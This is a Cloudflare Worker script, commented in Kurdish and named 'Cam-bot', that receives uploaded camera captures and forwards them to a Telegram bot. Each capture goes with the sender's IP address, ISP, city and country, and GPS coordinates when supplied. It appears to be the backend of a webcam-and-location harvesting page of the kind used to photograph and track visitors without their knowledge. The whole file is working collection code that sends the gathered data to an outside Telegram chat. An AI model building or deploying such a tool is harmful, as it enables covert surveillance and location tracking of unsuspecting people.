export default {
  async fetch(request, env) {
    const url = new URL(request.url);

    // ئەگەر داواکاری POST /send-photo بوو
    if (request.method === "POST" && url.pathname === "/send-photo") {
      try {
        const token = env.TELEGRAM_BOT_TOKEN;
        const chatId = env.TELEGRAM_CHAT_ID;

        if (!token || !chatId) {
          return jsonResponse(
            { ok: false, error: "Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID" },
            500
          );
        }

        const incomingForm = await request.formData();
        const photo = incomingForm.get("photo");

        if (!photo || typeof photo === "string") {
          return jsonResponse({ ok: false, error: "Missing photo file" }, 400);
        }

        // زانیاریی ناونیشان و تۆڕ لە Cloudflare
        const cf = request.cf || {};
        const ip = request.headers.get("CF-Connecting-IP") || "unknown";
        const area =
          [cf.city, cf.region, cf.country].filter(Boolean).join(", ") || "Unknown";
        const isp = cf.asOrganization || "Unknown ISP";

        const userCaption = String(incomingForm.get("caption") || "").trim();
        const finalCaption = [
          userCaption,
          `Area: ${area}`,
          `ISP: ${isp}`,
          `IP: ${ip}`,
        ]
          .filter(Boolean)
          .join("\n")
          .slice(0, 1024);

        // دروستکردنی FormData بۆ Telegram sendPhoto
        const tgForm = new FormData();
        tgForm.append("chat_id", String(chatId).trim());
        tgForm.append("photo", photo, photo.name || "capture.jpg");
        tgForm.append("caption", finalCaption);

        const tgRes = await fetch(
          `https://api.telegram.org/bot${String(token).trim()}/sendPhoto`,
          {
            method: "POST",
            body: tgForm,
          }
        );

        const tgText = await tgRes.text();
        if (!tgRes.ok) {
          return jsonResponse(
            { ok: false, status: tgRes.status, telegram: tgText },
            502
          );
        }

        // ئەگەر GPS (lat و lng) هەبوو، پینی نەخشەش بنێرە
        const lat = incomingForm.get("lat");
        const lng = incomingForm.get("lng");

        if (lat && lng && !Number.isNaN(Number(lat)) && !Number.isNaN(Number(lng))) {
          await fetch(
            `https://api.telegram.org/bot${String(token).trim()}/sendLocation`,
            {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify({
                chat_id: String(chatId).trim(),
                latitude: Number(lat),
                longitude: Number(lng),
              }),
            }
          );
        }

        return jsonResponse({ ok: true, telegram: safeJson(tgText) }, 200);
      } catch (err) {
        return jsonResponse(
          { ok: false, error: err?.message || "Worker error" },
          500
        );
      }
    }

    // ئەگەر Assets بەسترابووەوە، فایلە ستاتیکەکان (index.html) بگەڕێنەوە
    if (env.ASSETS && typeof env.ASSETS.fetch === "function") {
      return env.ASSETS.fetch(request);
    }

    return new Response("Cam-bot worker is running.", { status: 200 });
  },
};

function jsonResponse(data, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: { "Content-Type": "application/json; charset=utf-8" },
  });
}

function safeJson(text) {
  try {
    return JSON.parse(text);
  } catch {
    return text;
  }
}
